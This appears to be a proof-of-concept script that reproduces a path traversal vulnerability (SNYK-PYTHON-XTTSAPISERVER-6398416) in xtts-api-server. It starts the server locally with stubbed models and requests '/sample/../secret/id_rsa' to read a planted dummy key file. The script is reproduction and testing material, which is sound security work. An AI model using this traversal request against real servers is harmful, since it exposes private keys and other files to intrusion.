"""SNYK-PYTHON-XTTSAPISERVER-6398416: xtts-api-server's GET /sample/{file_name:path} joins the name
to the speaker folder unchecked, so ../ reads files outside it (path traversal). The real server
runs under uvicorn (its TTS model stack is stubbed, xtts_stubs.py); the PoC requests
/sample/../secret/id_rsa."""
import http.client
import os
import threading
import time

import xtts_stubs

os.makedirs("/tmp/xtts/secret", exist_ok=True)
with open("/tmp/xtts/secret/id_rsa", "w") as f:
    f.write("PRIVATE KEY outside the speaker folder\n")
os.chdir("/tmp/xtts")              # the server's default folders (speakers/, output/) are relative
xtts_stubs.install()
import uvicorn
from xtts_api_server.server import app

server = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=18310, log_level="warning"))
threading.Thread(target=server.run, daemon=True).start()
while not server.started:
    time.sleep(0.05)

c = http.client.HTTPConnection("127.0.0.1", 18310)
c.request("GET", "/sample/../secret/id_rsa")      # http.client sends the path as is
r = c.getresponse()
print("HTTP", r.status, r.read())
